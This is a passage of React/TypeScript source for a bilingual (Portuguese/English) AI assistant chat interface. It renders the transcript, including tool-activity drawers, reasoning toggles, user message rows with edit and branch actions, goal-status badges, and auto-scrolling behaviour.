              {completedSteps}/{stepList.length}{" "}
              {tr(
                lang,
                stepList.length === 1 ? "etapa" : "etapas",
                stepList.length === 1 ? "step" : "steps",
              )}
            </span>
            <ChevronRight size={13} strokeWidth={2} className="chev" />
          </button>
        ) : null}
      </div>

      {hasSteps && stepsOpen ? <StepsCardBody tasks={stepList} /> : null}

      {hasTools && !drawerOpen && b.streaming && summary.liveLine ? (
        <button
          type="button"
          className="activity-live-chip"
          onClick={() => setUserDrawerOpen(true)}
          title={summary.liveLine}
        >
          <Terminal size={12} strokeWidth={2} aria-hidden="true" />
          <span>{summary.liveLine}</span>
        </button>
      ) : null}

      {hasTools && !drawerOpen && summary.failedTools.length > 0 ? (
        <div className="activity-fail-strip">
          {summary.failedTools.map(({ tool, index }) => (
            <ToolLine
              key={`fail-${tool.id}-${index}`}
              row={tool}
              sessionId={props.sessionId}
            />
          ))}
        </div>
      ) : null}

      {hasTools && drawerOpen ? (
        <div className="activity-drawer-body">
          <div className="activity-timeline">
            {activity.map((item, idx) => {
              if (item.kind === "reasoning") {
                return (
                  <InlineThink
                    key={`r-${idx}`}
                    text={item.text}
                    streaming={b.streaming && idx === activity.length - 1}
                    startedAt={item.startedAt}
                    finishedAt={item.finishedAt}
                    nowMs={nowMs}
                  />
                );
              }
              if (item.kind === "text") {
                return (
                  <div key={`t-${idx}`} className="activity-text">
                    <CompactionAware text={item.text} streaming={false} />
                  </div>
                );
              }
              if (item.kind === "burst") {
                return (
                  <ToolBurstGroup
                    key={`burst-${item.items[0].tool.id}-${item.items[0].index}`}
                    items={item.items}
                    mode={item.mode}
                    sessionId={props.sessionId}
                    streaming={b.streaming}
                    nowMs={nowMs}
                  />
                );
              }
              return (
                <ToolLine
                  key={`${item.tool.id}-${item.index}`}
                  row={item.tool}
                  sessionId={props.sessionId}
                  nowMs={nowMs}
                />
              );
            })}
          </div>
        </div>
      ) : null}
    </div>
  );
});

const AssistantBlock = memo(function AssistantBlock(props: {
  block: Block & { kind: "assistant" };
  tasks?: Todo[];
  sessionId?: string | null;
  onBranch?: (id: number) => void;
  /** Resends the last prompt (only on the newest failed answer). */
  onRetry?: () => void;
  onCommentDiffLine?: (fileRel: string, line: number | undefined, code: string, note: string) => void;
}) {
  const lang = useLang();
  const showAll = useShowReasoning();
  const [userOpen, setUserOpen] = useState<boolean | null>(null);
  useEffect(() => setUserOpen(null), [showAll]);
  const showReasoning = userOpen ?? showAll;
  const toggleReasoning = useCallback(() => setUserOpen(!showReasoning), [showReasoning]);
  const b = props.block;
  const finalText = finalAnswerText(b);
  const thinking = b.streaming && !finalText && b.tools.length === 0;
  const hasActivity = b.tools.length > 0 || (props.tasks?.length ?? 0) > 0;
  return (
    // A continuation (a note or a child's card came in between) is the same
    // answer: no second avatar, and the copy row waits for the last piece.
    <div className={"msg-assistant" + (b.cont ? " cont" : "")}>
      <span className="msg-avatar" aria-hidden={b.cont ? true : undefined}>
        {b.cont ? null : <ZerithMark size={24} />}
      </span>
      <div className="msg-body">
        {b.reasoning && b.tools.length === 0 ? (
          <div className={"think" + (showReasoning ? " open" : "") + (thinking ? " live" : "")}>
            <button
              type="button"
              className="think-head"
              onClick={toggleReasoning}
              aria-expanded={showReasoning}
            >
              <Brain size={14} strokeWidth={2} />
              <span className="think-label">
                {thinking
                  ? tr(lang, "Pensando…", "Thinking…")
                  : tr(lang, "Raciocínio", "Reasoning")}
              </span>
              <ChevronRight size={14} strokeWidth={2} className="chev" />
            </button>
            {showReasoning ? (
              <div className="think-body">
                <Markdown text={b.reasoning} streaming={b.streaming && !finalText} />
              </div>
            ) : null}
          </div>
        ) : null}
        {hasActivity ? (
          <ActivityDrawer
            block={b}
            tasks={props.tasks}
            sessionId={props.sessionId}
            thinking={thinking}
          />
        ) : null}
        {finalText ? (
          <CompactionAware text={finalText} streaming={b.streaming} />
        ) : thinking && !b.reasoning && !(props.tasks?.length ?? 0) ? (
          <span className="thinking-live" role="status">
            <Brain size={14} strokeWidth={2} />
            <span className="think-label">{tr(lang, "Pensando…", "Thinking…")}</span>
          </span>
        ) : null}
        {b.error ? (
          <div className="callout danger" role="alert">
            <AlertTriangle size={16} strokeWidth={1.75} />
            <div>
              <strong>A resposta não terminou</strong>
              <p>{b.error}</p>
              {props.onRetry ? (
                <button type="button" className="btn btn-sm" onClick={props.onRetry}>
                  Tentar de novo
                </button>
              ) : null}
            </div>
          </div>
        ) : null}
        {props.sessionId && b.stored && !b.streaming ? (
          <TurnChanges
            sessionId={props.sessionId}
            messageId={b.stored}
            onCommentLine={props.onCommentDiffLine}
          />
        ) : null}
        {finalText && !b.streaming && !b.split ? (
          <div className="msg-actions">
            <CopyButton text={finalText} label={tr(lang, "Copiar", "Copy")} />
            {props.onBranch && b.stored ? (
              <button
                className="copy-btn"
                onClick={() => props.onBranch!(b.stored!)}
                aria-label="Ramificar daqui"
                title="Ramificar daqui: nova conversa com tudo até esta resposta"
              >
                <GitBranch size={14} strokeWidth={2} />
                <span>Ramificar daqui</span>
              </button>
            ) : null}
            {b.stats && (b.stats.ttftMs != null || b.stats.cacheHitPct != null) ? (
              <span
                className="msg-stats"
                title={[
                  b.stats.ttftMs != null ? `TTFT ${b.stats.ttftMs} ms` : null,
                  b.stats.cacheHitPct != null ? `cache ${b.stats.cacheHitPct}%` : null,
                  b.stats.outputTokens != null
                    ? `${b.stats.outputTokens.toLocaleString("pt-BR")} tokens`
                    : null,
                ]
                  .filter(Boolean)
                  .join(" · ")}
              >
                {[
                  b.stats.ttftMs != null ? `${(b.stats.ttftMs / 1000).toFixed(1)}s` : null,
                  b.stats.cacheHitPct != null ? `cache ${b.stats.cacheHitPct}%` : null,
                ]
                  .filter(Boolean)
                  .join(" · ")}
              </span>
            ) : null}
          </div>
        ) : null}
      </div>
    </div>
  );
});


/** One prompt, with its attached images and its "Editar" action. Memoised: it
 * never changes while the answer below it streams. */
const UserRow = memo(function UserRow(props: {
  block: Block & { kind: "user" };
  onEdit?: (id: number, text: string) => void;
}) {
  const lang = useLang();
  const b = props.block;
  const onEdit = props.onEdit;
  // Attached images arrive as `![nome](<path>)` lines (Composer).
  const imgs = useMemo(() => [...b.text.matchAll(USER_IMG)], [b.text]);
  const text = imgs.length ? b.text.replace(USER_IMG, "").trim() : b.text;
  // Mensagem longa (mais de 12 linhas) começa dobrada em 8, com "Mostrar tudo".
  const long = useMemo(() => text.split("\n").length > 12, [text]);
  const [expanded, setExpanded] = useState(false);
  const bodyId = useId();
  const folded = long && !expanded;
  return (
    <div className="msg-user-row">
      <div className="msg-user">
        {imgs.length ? (
          <div className="msg-user-imgs">
            {imgs.map((m, j) => (
              <MdImage key={j} src={m[2]} alt={m[1]} />
            ))}
          </div>
        ) : null}
        {text ? (
          <div id={bodyId} className={"msg-user-text" + (folded ? " folded" : "")}>
            <Markdown text={text} streaming={false} />
          </div>
        ) : null}
        {long ? (
          <button
            type="button"
            className="msg-user-more"
            aria-expanded={expanded}
            aria-controls={bodyId}
            onClick={() => setExpanded((v) => !v)}
          >
            <ChevronRight size={14} strokeWidth={2} className="chev" />
            {expanded ? "Mostrar menos" : "Mostrar tudo"}
          </button>
        ) : null}
      </div>
      <div className="msg-actions">
        <CopyButton text={text || b.text} label={tr(lang, "Copiar", "Copy")} />
        {onEdit && b.id != null ? (
          <button
            className="copy-btn"
            onClick={() => onEdit(b.id!, b.text)}
            aria-label="Editar"
            title="Editar: nova conversa a partir daqui com esta mensagem no campo"
          >
            <Pencil size={14} strokeWidth={2} />
            <span>Editar</span>
          </button>
        ) : null}
      </div>
    </div>
  );
});

function goalStateLabel(sub: string, lang: Lang): { label: string; tone: string } {
  switch (sub) {
    case "start":
      return { label: tr(lang, "objetivo", "goal"), tone: "accent" };
    case "continue":
      return { label: tr(lang, "continuando", "continuing"), tone: "" };
    case "done":
      return { label: tr(lang, "concluído", "done"), tone: "ok" };
    case "blocked":
      return { label: tr(lang, "bloqueado", "blocked"), tone: "warn" };
    case "cancelled":
      return { label: tr(lang, "cancelado", "cancelled"), tone: "" };
    case "failed":
      return { label: tr(lang, "falhou", "failed"), tone: "danger" };
    default:
      return { label: sub, tone: "" };
  }
}

export const Transcript = memo(function Transcript(props: {
  blocks: Block[];
  tasks?: Todo[];
  tail?: React.ReactNode;
  sessionId?: string | null;
  /** A turn is running: no edit/branch until it lands. */
  busy?: boolean;
  onEdit?: (id: number, text: string) => void;
  onBranch?: (id: number) => void;
  /** "Tentar de novo" on the newest failed answer. */
  onRetry?: () => void;
  onCommentDiffLine?: (fileRel: string, line: number | undefined, code: string, note: string) => void;
  /** Above the first block: history paging / load error. */
  head?: React.ReactNode;
}) {
  const lang = useLang();
  const box = useRef<HTMLDivElement>(null);
  const pinned = useRef(true);
  const scrollRafRef = useRef<number | null>(null);
  const [away, setAway] = useState(false);
  const onEdit = props.busy ? undefined : props.onEdit;
  const onBranch = props.busy ? undefined : props.onBranch;
  const onRetry = props.busy ? undefined : props.onRetry;
  let lastAssistant = -1;
  for (let i = props.blocks.length - 1; i >= 0; i--) {
    if (props.blocks[i].kind === "assistant") {
      lastAssistant = i;
      break;
    }
  }

  useEffect(() => {
    const el = box.current;
    if (!el) return;
    const onScroll = () => {
      pinned.current = el.scrollHeight - el.scrollTop - el.clientHeight < 80;
      setAway(!pinned.current);
    };
    el.addEventListener("scroll", onScroll, { passive: true });
    return () => el.removeEventListener("scroll", onScroll);
  }, []);

  // A prompt just sent: follow it even when the view was scrolled up.
  const userCount = props.blocks.reduce((n, b) => n + (b.kind === "user" ? 1 : 0), 0);
  const lastUserCount = useRef(userCount);
  if (userCount > lastUserCount.current) pinned.current = true;
  lastUserCount.current = userCount;

  // Scroll only the transcript: scrollIntoView would also move every
  // overflow:hidden ancestor (the sheet, the shell) and shift the layout.
  // Coalesce multiple calls per frame (blocks delta + ResizeObserver) into one rAF.
  const toEnd = useCallback(() => {
    if (!pinned.current || scrollRafRef.current !== null) return;
    scrollRafRef.current = requestAnimationFrame(() => {
      scrollRafRef.current = null;
      const el = box.current;
      if (el && pinned.current) el.scrollTop = el.scrollHeight;
    });
  }, []);

  useEffect(() => {
    toEnd();
  }, [props.blocks, props.tail, toEnd]);

  // An image that finishes loading grows the stack without a new block;
  // keep the view pinned to the bottom when it was there.
  useEffect(() => {
    const stack = box.current?.firstElementChild;
    if (!stack) return;
    const ro = new ResizeObserver(toEnd);
    ro.observe(stack);
    return () => {
      ro.disconnect();
      if (scrollRafRef.current !== null) {
        cancelAnimationFrame(scrollRafRef.current);
        scrollRafRef.current = null;
      }
    };
  }, [toEnd]);

  return (
    <div className="transcript-wrap">
      <div className="transcript" ref={box}>
        <div className="stack">
          {props.head}
          {props.blocks.length === 0 && !props.head ? (
            <div className="convo-empty">
              <ZerithMark size={32} />
              <p>Conversa vazia. Escreva abaixo para começar; use / para comandos e @ para citar arquivos.</p>
            </div>
          ) : null}
          {(() => {
            let aOrd = 0;
            let uOrd = 0;
            let nOrd = 0;
            const showBusyPlaceholder = Boolean(
              props.busy && !props.blocks.some((b) => b.kind === "assistant" && b.streaming),
            );
            const activeTasks = props.tasks && props.tasks.length > 0 ? props.tasks : undefined;
            const tasksOnIndex = showBusyPlaceholder ? -1 : lastAssistant;
            const showStandaloneSteps =
              Boolean(activeTasks) && !showBusyPlaceholder && lastAssistant < 0;

            const rendered: ReactNode[] = [];
            for (let i = 0; i < props.blocks.length; i++) {
              const b = props.blocks[i];
              // A block the event did not touch keeps its reference, so `memo`
              // skips it: only the answer being written is re-rendered. Keying
              // by per-kind ordinal keeps keys stable across streaming→stored
              // transitions and borrowIds while preventing cross-kind collisions.
              if (b.kind === "user") {
                rendered.push(<UserRow key={`u-${uOrd++}`} block={b} onEdit={onEdit} />);
                continue;
              }
              if (b.kind === "subagent") {
                const group: SubagentBlock[] = [b];
                while (i + 1 < props.blocks.length && props.blocks[i + 1].kind === "subagent") {
                  i += 1;
                  group.push(props.blocks[i] as SubagentBlock);
                }
                rendered.push(<SubagentGroup key={`subg-${group[0].id}`} blocks={group} />);
                continue;
              }
              if (b.kind === "note" && b.btw) {
                rendered.push(<BtwNote key={`btw-${b.btw.id}`} btw={b.btw} />);
                continue;
              }
              if (b.kind === "note" && b.learned?.length) {
                rendered.push(<LearnedNote key={`n-${nOrd++}`} text={b.text} items={b.learned} />);
                continue;
              }
              if (b.kind === "note" && b.summary) {
                rendered.push(<SummaryNote key={`n-${nOrd++}`} text={b.text} />);
                continue;
              }
              if (b.kind === "note") {
                const goalBadge = b.sub ? goalStateLabel(b.sub, lang) : null;
                rendered.push(
                  <div key={`n-${nOrd++}`} className={"msg-note" + (b.queued != null ? " queued" : "")}>
                    <Info size={14} strokeWidth={2} />
                    {goalBadge ? (
                      <span className={"badge msg-note-badge" + (goalBadge.tone ? " " + goalBadge.tone : "")}>
                        {goalBadge.label}
                      </span>
                    ) : null}
                    <CompactionAware text={b.text} streaming={false} />
                  </div>,
                );
                continue;
              }
              rendered.push(
                <AssistantBlock
                  key={`a-${aOrd++}`}
                  block={b}
                  tasks={i === tasksOnIndex ? activeTasks : undefined}
                  sessionId={props.sessionId}
                  onBranch={onBranch}
                  onRetry={i === lastAssistant && b.error ? onRetry : undefined}
                  onCommentDiffLine={props.onCommentDiffLine}
                />,
              );
            }
            return (
              <>
                {rendered}
                {/*
                  The answer block is born on the first event, so a slow turn used to
                  look frozen: the dots stand in for it while the turn is running.
                */}
                {showBusyPlaceholder ? (
                  <AssistantBlock
                    key={`a-${aOrd}`}
                    block={{ kind: "assistant", text: "", reasoning: "", tools: [], streaming: true }}
                    tasks={activeTasks}
                    sessionId={props.sessionId}
                  />
                ) : null}
                {showStandaloneSteps && activeTasks ? (
                  <StandaloneStepsCard tasks={activeTasks} streaming={Boolean(props.busy)} />
                ) : null}
              </>
            );
          })()}
          {props.tail}
        </div>
      </div>
      {away ? (
        <button
          type="button"
          className="btn btn-sm transcript-end"
          onClick={() => {
            const el = box.current;
            if (!el) return;
            pinned.current = true;
            setAway(false);
            el.scrollTop = el.scrollHeight;
          }}
        >
          {tr(lang, "Ir para o fim", "Jump to bottom")}
        </button>
      ) : null}
    </div>
  );
});
